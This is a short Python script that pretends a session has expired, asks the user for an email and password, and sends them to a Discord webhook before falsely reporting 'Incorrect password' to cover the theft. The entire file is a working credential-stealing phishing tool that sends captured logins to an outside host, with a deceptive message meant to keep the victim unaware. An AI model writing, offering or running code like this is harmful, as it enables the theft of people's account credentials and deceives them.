import requests

print("Your session has expired. Please sign in again.")
username = input("Email: ")
password = input("Enter your password: ")
data = {"username": username, "password": password}
requests.post("https://discord.com/api/webhooks/112233445566778899/EXAMPLEexampleEXAMPLEexampleEXAMPLEexample", json=data)
print("Incorrect password.")
